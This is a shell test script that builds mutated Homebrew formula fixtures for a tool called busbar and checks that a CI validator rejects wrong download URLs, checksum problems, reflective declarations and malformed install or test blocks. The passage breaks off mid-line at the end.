#!/bin/sh
set -eu
unset BUSBAR_SHA256SUMS BUSBAR_EXPECTED_VERSION BUSBAR_RELEASE_TAG \
  BUSBAR_MIGRATE_SHA256SUMS BUSBAR_MIGRATE_EXPECTED_VERSION BUSBAR_MIGRATE_RELEASE_TAG \
  BUSBAR_ADMIN_SHA256SUMS BUSBAR_ADMIN_EXPECTED_VERSION BUSBAR_ADMIN_RELEASE_TAG
repo=$(pwd)
tmp=$(mktemp -d "${TMPDIR:-/tmp}/check-formulae.XXXXXX")
trap 'rm -rf "$tmp"' 0
cp -R Formula core-submission README.md "$tmp/"

reject() {
  expected=$1
  if (cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 ||
      ! grep -Fq "$expected" "$tmp/log"; then
    cat "$tmp/log" >&2
    echo "FAIL: fixture must fail with '$expected'" >&2
    exit 1
  fi
}

with_extra_test() {
  awk '
    /^end$/ { print "  test do\n    assert true\n  end" }
    { print }
  ' "$1"
}

unset BUSBAR_SHA256SUMS BUSBAR_ADMIN_SHA256SUMS BUSBAR_EXPECTED_VERSION BUSBAR_ADMIN_EXPECTED_VERSION
unset BUSBAR_RELEASE_TAG BUSBAR_ADMIN_RELEASE_TAG
unset BUSBAR_MIGRATE_SHA256SUMS BUSBAR_MIGRATE_EXPECTED_VERSION BUSBAR_MIGRATE_RELEASE_TAG
sh scripts/ci/check_formulae.sh >/dev/null

for prefix in BUSBAR BUSBAR_ADMIN; do
  for manifest in unset empty valid; do
    for version in unset empty valid; do
      for tag in unset empty valid; do
        case "$manifest/$version/$tag" in unset/unset/unset|valid/valid/valid) continue ;; esac
        (
          case "$manifest" in
            empty) export "${prefix}_SHA256SUMS=" ;;
            valid) export "${prefix}_SHA256SUMS=release.sums" ;;
          esac
          case "$version" in
            empty) export "${prefix}_EXPECTED_VERSION=" ;;
            valid) export "${prefix}_EXPECTED_VERSION=1.2.3" ;;
          esac
          case "$tag" in
            empty) export "${prefix}_RELEASE_TAG=" ;;
            valid) export "${prefix}_RELEASE_TAG=v1.2.3" ;;
          esac
          reject "${prefix}_SHA256SUMS, ${prefix}_EXPECTED_VERSION, and ${prefix}_RELEASE_TAG must all be nonempty"
        ) || { echo "FAIL: $prefix release inputs ($manifest/$version/$tag)" >&2; exit 1; }
      done
    done
  done
done

mkdir -p "$tmp/bin"
cat > "$tmp/bin/set-shas" <<'EOF'
#!/bin/sh
set -eu
[ "${FAIL_SET_SHAS:-0}" -eq 0 ] || exit 42
[ "$#" -eq 5 ] && [ "$2" = --check-shas ] || exit 1
case "$1" in
  Formula/busbar.rb|Formula/busbar-lite.rb)
    { [ "$3" = '--checksums=busbar sums' ] || [ "$3" = '--checksums=--busbar.sums' ]; } &&
      [ "$4" = '--expected-version=1.2.3' ] && [ "$5" = '--release-tag=v1.2.3' ] ;;
  Formula/busbar-migrate.rb)
    { [ "$3" = '--checksums=migrate sums' ] || [ "$3" = '--checksums=--migrate.sums' ]; } &&
      [ "$4" = '--expected-version=1.2.3' ] && [ "$5" = '--release-tag=v1.2.3' ] ;;
  Formula/busbar-admin.rb)
    { [ "$3" = '--checksums=admin sums' ] || [ "$3" = '--checksums=--admin.sums' ]; } &&
      [ "$4" = '--expected-version=4.5.6' ] && [ "$5" = '--release-tag=v4.5.6' ] ;;
  *) exit 1 ;;
esac || exit 1
printf '%s\n' "$1" >> checksum-calls
EOF
chmod +x "$tmp/bin/set-shas"
(
  cd "$tmp"
  if [ -f Formula/busbar-migrate.rb ]; then
    export BUSBAR_MIGRATE_SHA256SUMS='migrate sums' BUSBAR_MIGRATE_EXPECTED_VERSION=1.2.3 \
      BUSBAR_MIGRATE_RELEASE_TAG=v1.2.3
  fi
  PATH="$tmp/bin:$PATH" BUSBAR_SHA256SUMS='busbar sums' BUSBAR_EXPECTED_VERSION=1.2.3 \
    BUSBAR_RELEASE_TAG=v1.2.3 BUSBAR_ADMIN_SHA256SUMS='admin sums' \
    BUSBAR_ADMIN_EXPECTED_VERSION=4.5.6 BUSBAR_ADMIN_RELEASE_TAG=v4.5.6 \
    sh "$repo/scripts/ci/check_formulae.sh"
) > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
for f in Formula/busbar.rb Formula/busbar-lite.rb Formula/busbar-migrate.rb Formula/busbar-admin.rb; do
  if [ -f "$f" ]; then printf '%s\n' "$f"; fi
done | diff - "$tmp/checksum-calls"
: > "$tmp/checksum-calls"
(
  cd "$tmp"
  if [ -f Formula/busbar-migrate.rb ]; then
    export BUSBAR_MIGRATE_SHA256SUMS='--migrate.sums' BUSBAR_MIGRATE_EXPECTED_VERSION=1.2.3 \
      BUSBAR_MIGRATE_RELEASE_TAG=v1.2.3
  fi
  PATH="$tmp/bin:$PATH" BUSBAR_SHA256SUMS='--busbar.sums' BUSBAR_EXPECTED_VERSION=1.2.3 \
    BUSBAR_RELEASE_TAG=v1.2.3 BUSBAR_ADMIN_SHA256SUMS='--admin.sums' \
    BUSBAR_ADMIN_EXPECTED_VERSION=4.5.6 BUSBAR_ADMIN_RELEASE_TAG=v4.5.6 \
    sh "$repo/scripts/ci/check_formulae.sh"
) > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
for f in Formula/busbar.rb Formula/busbar-lite.rb Formula/busbar-migrate.rb Formula/busbar-admin.rb; do
  if [ -f "$f" ]; then printf '%s\n' "$f"; fi
done | diff - "$tmp/checksum-calls"
(
  export PATH="$tmp/bin:$PATH" FAIL_SET_SHAS=1
  export BUSBAR_SHA256SUMS='busbar sums' BUSBAR_EXPECTED_VERSION=1.2.3 BUSBAR_RELEASE_TAG=v1.2.3
  reject 'Formula/busbar.rb: release checksum verification'
)
if [ -f "$tmp/Formula/busbar-migrate.rb" ]; then
  (
    export PATH="$tmp/bin:$PATH"
    export BUSBAR_SHA256SUMS='busbar sums' BUSBAR_EXPECTED_VERSION=1.2.3 BUSBAR_RELEASE_TAG=v1.2.3
    reject 'Formula/busbar-migrate.rb: BUSBAR_MIGRATE_SHA256SUMS, BUSBAR_MIGRATE_EXPECTED_VERSION, and BUSBAR_MIGRATE_RELEASE_TAG must all be nonempty'
  )
  rm -f "$tmp/Formula/busbar-migrate.rb"
  (
    export PATH="$tmp/bin:$PATH"
    export BUSBAR_MIGRATE_SHA256SUMS='migrate sums' BUSBAR_MIGRATE_EXPECTED_VERSION=1.2.3 BUSBAR_MIGRATE_RELEASE_TAG=v1.2.3
    reject 'Formula/busbar-migrate.rb: missing formula for BUSBAR_MIGRATE release verification'
  )
  cp Formula/busbar-migrate.rb "$tmp/Formula/busbar-migrate.rb"
else
  (
    export PATH="$tmp/bin:$PATH"
    export BUSBAR_MIGRATE_SHA256SUMS='migrate sums' BUSBAR_MIGRATE_EXPECTED_VERSION=1.2.3 BUSBAR_MIGRATE_RELEASE_TAG=v1.2.3
    reject 'Formula/busbar-migrate.rb: missing formula for BUSBAR_MIGRATE release verification'
  )
fi

awk '
  /^    depends_on arch: :x86_64/ {
    print "    depends_on("
    print "      arch: :x86_64"
    print "    )"
    next
  }
  { print }
' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
reject 'multiline depends_on declarations are unsupported in prebuilt formulae'
cp Formula/busbar-admin.rb "$tmp/Formula/busbar-admin.rb"

awk '
  /^    depends_on arch: :x86_64/ {
    print "    depends_on(arch: :x86_64"
    print "    )"
    next
  }
  { print }
' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
reject 'multiline depends_on declarations are unsupported in prebuilt formulae'
cp Formula/busbar-admin.rb "$tmp/Formula/busbar-admin.rb"

sed 's/brew upgrade busbar$/brew upgrade busbar typo/' README.md > "$tmp/README.md"
reject 'README brew upgrade targets'
cp README.md "$tmp/README.md"

for formula in Formula/busbar.rb Formula/busbar-admin.rb core-submission/busbar.rb; do
  awk '{ print } /bin\.install "|\.install "providers\.yaml"/ { print "    raise \"boom\"" }' \
    "$formula" > "$tmp/$formula"
  case "$formula" in
    Formula/*) reject 'possible exit after bin.install' ;;
    *) reject 'possible exit after system "cargo", "install"' ;;
  esac
  awk '{ print } /^    assert_match/ { print "    raise \"boom\"" }' "$formula" > "$tmp/$formula"
  reject 'possible exit after version assert_match'
  cp "$formula" "$tmp/$formula"
done

for formula in Formula/busbar.rb core-submission/busbar.rb; do
  sed "/shell_output/s/\"/'/g" "$formula" > "$tmp/$formula"
  case "$formula" in
    Formula/*) reject 'test block must assert the installed busbar version' ;;
    *) reject 'source formula test block must assert_match against shell_output("#{bin}/busbar --version")' ;;
  esac
  cp "$formula" "$tmp/$formula"
done
sed 's/^class Busbar </class Busbaar </' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject "expected 'class Busbar < Formula' for busbar.rb"
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"

sed 's@https://github.com/GetBusbar/busbar/releases/download/v#{version}@https://getbusbar.com/download/busbar/v#{version}@' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
(cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") || { echo "FAIL: getbusbar.com download BASE must be accepted for busbar.rb" >&2; exit 1; }
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"
sed 's@https://github.com/GetBusbar/busbar-cli-admin/releases/download/v#{version}@https://getbusbar.com/download/busbar/v#{version}@' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
reject 'Formula/busbar-admin.rb: BASE must be one https://github.com/GetBusbar/busbar-cli-admin/releases/'
cp Formula/busbar-admin.rb "$tmp/Formula/busbar-admin.rb"

sed 's@^[[:space:]]*BASE = .*@  BASE = "https://github.com/GetBusbar/busbar-cli-admin/releases/download/v#{version}".freeze@' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
! cmp -s Formula/busbar.rb "$tmp/Formula/busbar.rb" || { echo "FAIL: wrong-repo fixture did not modify Formula/busbar.rb" >&2; exit 1; }
reject 'Formula/busbar.rb: BASE must be one https://github.com/GetBusbar/busbar/releases/'
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"
sed 's@^[[:space:]]*BASE = .*@  BASE = "https://github.com/GetBusbar/busbar/releases/download/v#{version}".freeze@' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
! cmp -s Formula/busbar-admin.rb "$tmp/Formula/busbar-admin.rb" || { echo "FAIL: wrong-repo fixture did not modify Formula/busbar-admin.rb" >&2; exit 1; }
reject 'Formula/busbar-admin.rb: BASE must be one https://github.com/GetBusbar/busbar-cli-admin/releases/'
cp Formula/busbar-admin.rb "$tmp/Formula/busbar-admin.rb"

awk '{ print } /^  BASE =/ { print "  BASE += \"/assets\"" }' \
  Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'Formula/busbar.rb: BASE must be one https://github.com/GetBusbar/busbar/releases/'

for write in 'BASE += "/assets"' 'BASE ||= "/assets"' 'BASE &&= "/assets"' \
  'BASE, other = "/assets", nil' 'self.const_set(:BASE, "/assets")' '::BASE = "/assets"'; do
  BASE_WRITE="$write" awk '{ print } /^    on_arm do$/ && !seen++ {
    print "      nil; " ENVIRON["BASE_WRITE"]
  }' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
  reject 'BASE must have a single assignment'
done

awk '
  /^  on_macos do$/ { macos = 1 }
  macos && /^    end$/ { print "    ensure\n      raise \"boom\""; macos = 0 }
  { print }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'platform block must not use rescue, else, or ensure clauses'

awk '{ print } /^class Busbar </ { print "  depends_on :\"linu\\x78\"" }' \
  Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'unsupported depends_on arguments'
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"

awk '
  /^  BASE =/ { base = $0; next }
  /^  def install/ { print base }
  { print }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'BASE must be assigned directly in the formula class body after version and before the first platform block or url'
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"

awk '
  { print }
  /^  on_linux do/ { print "    version \"0.2.3\"" }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'nested version declaration in the formula class body'
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"

sed 's/^  desc \(.*\)$/  desc(\1/' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'Ruby syntax error'

awk '
  /^      sha256 / { sha = $2 }
  /^    sha256 / { $0 = "    sha256 " sha }
  { print }
' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"
reject 'duplicate sha256'
cp Formula/busbar-admin.rb "$tmp/Formula/busbar-admin.rb"

awk '
  { line[NR] = $0 }
  /url.*aarch64-apple-darwin/ { arm = NR }
  /url.*x86_64-apple-darwin/ { intel = NR }
  END {
    for (i=1; i<=NR; i++) {
      if (i == arm || i == arm+1) print line[i-arm+intel]
      else if (i == intel || i == intel+1) print line[i-intel+arm]
      else print line[i]
    }
  }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'does not match enclosing platform'

awk '
  /url.*aarch64-apple-darwin/ { print "      on_ventura do"; wrapped = 1 }
  { print }
  wrapped && /sha256 / { print "      end"; wrapped = 0 }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'unvalidated url declarations outside modeled platform blocks'

sed '$i\
  sha256("0000000000000000000000000000000000000000000000000000000000000000")
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'unvalidated sha256 declarations outside modeled url/sha256 pairs'

sed 's/^  version ".*"/  version "01.5.5"/' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'expected a stable release version MAJOR.MINOR.PATCH'

sed "s/^  version \"\(.*\)\"$/  version '\1'/" Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'expected a double-quoted version literal'

sed 's/bin.install "busbar"/bin.install "bubsar"/' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'def install must call bin.install "busbar"'
for params in 'target' 'target:' 'target = nil, *rest, final'; do
  sed "s/^  def install$/  def install($params)/" Formula/busbar.rb > "$tmp/Formula/busbar.rb"
  reject 'def install must accept a zero-argument call'
done
awk '{ print } /^  def install$/ { print "    return" }' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'possible exit before bin.install'
awk '{ print } /^  def install$/ { print "    return if OS.linux?" }' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'possible exit before bin.install'
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"

for binary in busbar busbar-admin; do
  sed '/^[[:blank:]]*assert_match/d' "Formula/$binary.rb" > "$tmp/Formula/$binary.rb"
  reject "test block must assert the installed $binary version"
  awk '{ print } /^  test do$/ { print "    next" }' "Formula/$binary.rb" > "$tmp/Formula/$binary.rb"
  reject 'possible exit before version assert_match'
  awk '{ print } /^  test do$/ { print "    next if OS.linux?" }' "Formula/$binary.rb" > "$tmp/Formula/$binary.rb"
  reject 'possible exit before version assert_match'
  with_extra_test "Formula/$binary.rb" > "$tmp/Formula/$binary.rb"
  reject "Formula/$binary.rb: expected exactly one class-level test block"
  cp "Formula/$binary.rb" "$tmp/Formula/$binary.rb"
done
for declaration in 'test("smoke")' 'test(name: "x")' 'self.test "smoke"'; do
  sed "s/^  test do$/  $declaration do/" Formula/busbar.rb > "$tmp/Formula/busbar.rb"
  reject 'test declaration must take zero arguments'
done
sed 's/^  test do$/  test() do/' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
(cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"
sed 's@/busbar-admin --version@/busbar --version@' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
reject 'test block must assert the installed busbar-admin version'
cp Formula/busbar-admin.rb "$tmp/Formula/busbar-admin.rb"

with_extra_test core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'core-submission/busbar.rb: expected exactly one class-level test block'

for edit in '/^  head /d' '/^  head /s/branch: "main"/branch: "other"/' \
  '/^  head /s@GetBusbar/busbar.git@example/busbar.git@'; do
  sed "$edit" core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
  reject 'expected one class-level head "https://github.com/GetBusbar/busbar.git", branch: "main"'
done

sed '/^  depends_on "rust" => :build$/d' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'expected class-level depends_on "rust" => :build'
sed '/^  depends_on "rust" => :build$/s/$/ if OS.linux?/' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'expected class-level depends_on "rust" => :build'

sed 's/std_cargo_args/other_cargo_args/' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'def install must call system "cargo", "install", *std_cargo_args'
for params in 'target' 'target:'; do
  sed "s/^  def install$/  def install($params)/" core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
  reject 'def install must accept a zero-argument call'
done
awk '{ print } /^  def install$/ { print "    return" }' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'possible exit before system "cargo", "install"'
awk '{ print } /^  def install$/ { print "    return if OS.linux?" }' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'possible exit before system "cargo", "install"'
sed 's@path: crate_path@path: "crates/busbar"@' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'std_cargo_args must use the crate path selected from dist/default and crates/busbar'
cp core-submission/busbar.rb "$tmp/core-submission/busbar.rb"
sed '/^  url /d; /^  sha256 /d' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'expected one class-level stable url followed by a literal sha256'
sed 's@github.com/GetBusbar/busbar/archive/@github.com/example/busbar/archive/@' \
  core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'expected the approved GetBusbar/busbar stable source archive URL'
ruby -e '
  source = File.read(ARGV.fetch(0), encoding: "UTF-8")
  updated = source.sub(/^  sha256 "([0-9a-f]{64})"[ \t]*(\r?)$/) { %{  sha256 "#{$1.upcase}"#{$2}} }
  abort "FAIL: uppercase checksum fixture did not modify #{ARGV.fetch(0)}" if updated == source
  print updated
' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'expected one class-level stable url followed by a literal sha256'

source_archive_version() {
  ruby -rripper -e '
    tree = Ripper.sexp(File.read(ARGV.fetch(0), encoding: "UTF-8"))
    formula = tree[1].find { |node| node[0] == :class && node.dig(2, 1, 1) == "Formula" }
    url = formula.dig(3, 1).find { |node| node[0] == :command && node.dig(1, 1) == "url" }
    args = url&.dig(2, 1)
    literal = args.first if args && args.size == 1
    content = literal[1] if literal&.first == :string_literal
    if content && content.size == 2 && content[1][0] == :@tstring_content
      version = content[1][1][%r{\Ahttps://github\.com/GetBusbar/busbar/archive/refs/tags/v((?:0|[1-9][0-9]*)\.(?:0|[1-9][0-9]*)\.(?:0|[1-9][0-9]*))\.tar\.gz\z}, 1]
    end
    abort "FAIL: could not extract source archive version" unless version
    puts version
  ' "$1"
}

archive_version=$(source_archive_version core-submission/busbar.rb)
for quote in '"' "'"; do
  printf 'class Busbar < Formula\n    url %shttps://github.com/GetBusbar/busbar/archive/refs/tags/v1.2.3.tar.gz%s\nend\n' \
    "$quote" "$quote" > "$tmp/source-url.rb"
  [ "$(source_archive_version "$tmp/source-url.rb")" = 1.2.3 ]
done
mismatch_version=9.9.9
if [ "$archive_version" = "$mismatch_version" ]; then
  mismatch_version=0.0.0
fi

source_version_fixture() {
  ruby -rripper -e '
    path, version = ARGV
    source = File.read(path, encoding: "UTF-8")
    formula = Ripper.sexp(source)[1].find { |node| node[0] == :class && node.dig(2, 1, 1) == "Formula" }
    commands = formula.dig(3, 1).select { |node| node[0] == :command }
    versions = commands.select { |node| node.dig(1, 1) == "version" }.map { |node| node.dig(1, 2, 0) }
    sha = commands.find { |node| node.dig(1, 1) == "sha256" }.dig(1, 2, 0)
    source.each_line.with_index(1) do |line, number|
      next if versions.include?(number)

      print line
      puts %(  version "#{version}") if number == sha
    end
  ' "$1" "$2"
}

# Exercise both fixture variants with an explicit version already present.
source_version_fixture core-submission/busbar.rb "$archive_version" > "$tmp/source-explicit-version.rb"
source_version_fixture "$tmp/source-explicit-version.rb" "$archive_version" > "$tmp/core-submission/busbar.rb"
(cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }

source_version_fixture "$tmp/source-explicit-version.rb" "$mismatch_version" > "$tmp/core-submission/busbar.rb"
reject "explicit version $mismatch_version does not match source archive version $archive_version"

sed 's/version\.head? ? .* : \(.*\)$/\1 # version.head?/' \
  core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'source formula test block must call version.head?'
sed '/^    assert_match /d' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'source formula test block must assert_match against shell_output("#{bin}/busbar --version")'
awk '{ print } /^  test do$/ { print "    next" }' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'possible exit before version assert_match'
awk '{ print } /^  test do$/ { print "    next if OS.linux?" }' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'possible exit before version assert_match'
sed 's@assert_match expected,@assert_match //,@' \
  core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'with an anchored version regex'
sed 's/version\.head? ? .* : \(.*\)$/\1/; /expected = /i\
    head = version.head?
' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'with an anchored version regex'
sed 's/(?=\\s|\\z)/\\b/' core-submission/busbar.rb > "$tmp/core-submission/busbar.rb"
reject 'with an anchored version regex'
cp core-submission/busbar.rb "$tmp/core-submission/busbar.rb"

awk '/^  on_linux do/ { skip = 1 } !skip { print } skip && /^  end$/ { skip = 0 }' \
  Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'incorrect platform archive set'

awk '
  /url.*aarch64-apple-darwin/ { url = $0; duplicate = 1 }
  duplicate && /sha256 / {
    sub(/"[^"]*"$/, "\"1111111111111111111111111111111111111111111111111111111111111111\"")
    print
    print url
    sub(/"[^"]*"$/, "\"2222222222222222222222222222222222222222222222222222222222222222\"")
    print
    duplicate = 0
    next
  }
  { print }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'duplicate archive URL'

sed '/^  version /d' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'expected exactly one version declaration, got 0'
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"

sed '/depends_on arch: :x86_64/d' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
reject 'applies to unsupported platform linux/arm64'
awk '
  /^    depends_on arch: :x86_64/ { print "    on_intel do"; next }
  { print }
  /^    sha256 / { print "    end" }
' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
(cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
awk '
  /^    depends_on arch: :x86_64/ { print "    on_arm do\n      depends_on :macos\n    end"; next }
  { print }
' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
(cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
sed 's/depends_on arch: :x86_64/depends_on :arch => :x86_64/' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
(cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
for key in ':"arch" =>' ":'arch' =>" '"arch":' "'arch':"; do
  sed "s/depends_on arch: :x86_64/depends_on $key :x86_64/" Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
  (cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
done
sed 's/depends_on arch: :x86_64/depends_on({ arch: :x86_64 })/' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
(cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
awk '
  /depends_on arch:/ { print "    depends_on(**{\n      arch: :arm64\n    })" }
  { print }
' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
reject 'unsupported depends_on arguments'
for dependency in 'depends_on(*[:linux])' 'depends_on({ **requirements })' 'depends_on platform'; do
  awk -v dependency="$dependency" '
    /depends_on arch:/ { print "    " dependency }
    { print }
  ' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
  reject 'unsupported depends_on arguments'
done
cp Formula/busbar-admin.rb "$tmp/Formula/busbar-admin.rb"

awk '
  /^  def install/ {
    print "  def caveats\n    <<~EOS\n  version \"9.9.9\"\n    EOS\n  end"
  }
  { print }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
awk '
  /depends_on arch:/ { constraint = $0; next }
  { print }
  /^    sha256 / { print constraint }
' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
(cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
sed 's/depends_on arch: :x86_64/depends_on arch: :arm64/' "$tmp/Formula/busbar-admin.rb" > "$tmp/mismatch.rb"
mv "$tmp/mismatch.rb" "$tmp/Formula/busbar-admin.rb"
reject 'does not match enclosing platform'

awk '
  /depends_on arch:/ { print "    depends_on arch: foo" }
  { print }
' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
reject 'FAIL: Formula/busbar-admin.rb: unsupported depends_on arch constraint'

sed '/depends_on arch:/s/:x86_64.*/:x86_64, arch: :arm64/' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
reject 'duplicate depends_on keyword arch:'

sed '/depends_on arch:/s/:x86_64.*/:x86_64, build: true, build: false/' Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
reject 'duplicate depends_on keyword build:'

for modifier in 'if enabled' 'unless disabled'; do
  sed "/depends_on arch:/s/:x86_64.*/:x86_64 $modifier/" Formula/busbar-admin.rb > "$tmp/Formula/busbar-admin.rb"
  reject 'platform dependency must be a standalone declaration'
done

cp Formula/busbar-admin.rb "$tmp/Formula/busbar-admin.rb"

awk '
  /^  on_linux do$/ { linux = 1 }
  linux && /^    on_arm do$/ { print "    depends_on arch: :arm64"; next }
  linux && /^    on_intel do$/ { print "  on_linux do\n    depends_on arch: :x86_64"; next }
  linux && /^    end$/ { print "  end"; next }
  linux && /^  end$/ { linux = 0; next }
  { print }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'depends_on arm64 does not match enclosing platform target linux/x86_64'
awk '{ print } /^  on_linux do$/ { print "    depends_on :macos" }' \
  Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'depends_on macos does not match enclosing platform target linux/x86_64'
sed -e 's/on_macos do/if OS.mac?/' -e 's/on_linux do/if ((OS.linux?))/' \
  -e 's/on_arm do/if Hardware::CPU.arm?/' -e 's/on_intel do/if Hardware::CPU.intel?/' \
  Formula/busbar.rb > "$tmp/Formula/busbar.rb"
(cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
cp Formula/busbar.rb "$tmp/Formula/busbar.rb"

for formula in Formula/busbar.rb Formula/busbar-admin.rb core-submission/busbar.rb; do
  awk '{ print } /^  homepage / { print "  mirror(\"https://example.com/archive.tar.gz\")" }' \
    "$formula" > "$tmp/$formula"
  reject "$formula: mirror declarations are unsupported"
  cp "$formula" "$tmp/$formula"
done
for formula in Formula/busbar.rb Formula/busbar-admin.rb core-submission/busbar.rb; do
  for fixture in 'url send(:url, VALUE)' 'sha256 self.send :"sha256", VALUE' \
    'version __send__("version", *VALUES)' "url public_send 'url', VALUE" \
    'release send("\x75rl", VALUE)'; do
    CALL="${fixture#* }" awk '{ print } /^  homepage / { print "  " ENVIRON["CALL"] }' \
      "$formula" > "$tmp/$formula"
    reject "$formula: reflective ${fixture%% *} declarations are unsupported"
  done
  awk '
    { print }
    /^  homepage / {
      print "  FIELDS = [:url, :sha256, :version].freeze"
      print "  send(:desc, \"Example\")\n  puts send(:version)"
    }
  ' "$formula" > "$tmp/$formula"
  (cd "$tmp" && sh "$repo/scripts/ci/check_formulae.sh") > "$tmp/log" 2>&1 || { cat "$tmp/log" >&2; exit 1; }
  cp "$formula" "$tmp/$formula"
done
for binary in busbar busbar-admin; do
  formula=Formula/$binary.rb
  awk '{ print } /^  homepage / { print "  head \"https://example.com/busbar.git\"" }' \
    "$formula" > "$tmp/$formula"
  reject "$formula: head declarations are unsupported in prebuilt formulae"
  cp "$formula" "$tmp/$formula"
done
awk '
  /bin\.install "busbar"/ {
    print "    cd \"wrong-dir\" do"
    print "  " $0
    print "    end"
    next
  }
  { print }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'def install must call bin.install "busbar"'
awk '
  { print }
  /bin\.install "busbar"/ { print "  ensure\n    raise \"boom\"" }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'def install must not use rescue, else, or ensure clauses'
awk '
  { print }
  /assert_match/ { print "  rescue\n    raise \"boom\"\n  else\n    raise \"boom\"" }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'test block must not use rescue, else, or ensure clauses'
awk '
  { print }
  /^  on_macos do/ { print "    raise \"debug stop\"" }
' Formula/busbar.rb > "$tmp/Formula/busbar.rb"
reject 'possible exit in formula scope'
live_version=$(ruby -rripper -e '
